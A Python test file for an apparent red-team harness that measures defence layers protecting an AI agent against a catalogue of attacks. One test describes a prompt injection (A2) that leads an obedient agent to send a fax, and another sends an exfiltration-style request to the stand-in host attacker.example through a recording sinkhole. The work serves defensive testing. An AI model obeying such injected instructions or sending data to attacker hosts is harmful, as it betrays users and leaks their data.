"""redteam/run.py measures what it says: the baseline falls, every layer on stops the catalogue, benign work passes."""
import os

from redteam import run
from redteam.attacks import ATTACKS, BENIGN
from redteam.world import Sinkhole

ALL_ON = ("all on", run.NOT_BUILT)
BASELINE = ("baseline", run.BUILT + run.NOT_BUILT)


def test_baseline_falls_and_every_layer_on_stops_the_catalogue():
    before = dict(os.environ)
    results = run.measure(ATTACKS, [BASELINE, ALL_ON])
    assert dict(os.environ) == before  # TWIN's settings do not leak out of the run
    fell = [a["id"] for a in ATTACKS if not results[(a["id"], "baseline")]["through"]]
    through = [a["id"] for a in ATTACKS if results[(a["id"], "all on")]["through"]]
    assert fell == [] and through == []
    assert all(results[(a["id"], "all on")]["stopped_by"] for a in ATTACKS)


def test_benign_tasks_pass_with_every_layer_on():
    results = run.measure(BENIGN, [ALL_ON])
    assert [b["id"] for b in BENIGN if not results[(b["id"], "all on")]["through"]] == []


def test_a_layer_that_hides_the_injection_stops_the_obedient_agent():
    """A2 with only SAN on: the agent never sees the number, so it never faxes. With only TWIN on, it does."""
    a2 = [a for a in ATTACKS if a["id"] == "A2"]
    only = {name: disabled for name, disabled in run.configs() if name in ("SAN only", "TWIN only")}
    results = run.measure(a2, list(only.items()))
    assert not results[("A2", "SAN only")]["through"] and results[("A2", "SAN only")]["stopped_by"] == ["SAN"]
    assert results[("A2", "TWIN only")]["through"]


def test_the_sinkhole_records_and_forwards_nothing():
    import urllib.request
    sink = Sinkhole()
    try:
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({"http": sink.url}))
        assert opener.open("http://attacker.example/c?d=x", timeout=5).status == 200
        assert sink.requests == [{"host": "attacker.example", "method": "GET", "path": "http://attacker.example/c?d=x",
                                  "body": ""}]
    finally:
        sink.stop()


def test_trace_renders_every_attack_and_layer():
    results = {(a["id"], name): {"through": False, "evidence": "", "stopped_by": ["ARG"]}
               for a in ATTACKS for name, _ in run.configs()}
    benign = {(b["id"], "all on"): {"through": True, "evidence": "", "stopped_by": []} for b in BENIGN}
    text = run.render(results, benign, 1.0)
    assert all(f"| {a['id']} |" in text for a in ATTACKS)
    assert all(f"### Layer `{layer}`" in text for layer in run.BUILT)
    assert "**THROUGH**" not in text.split("### Matrix")[1]
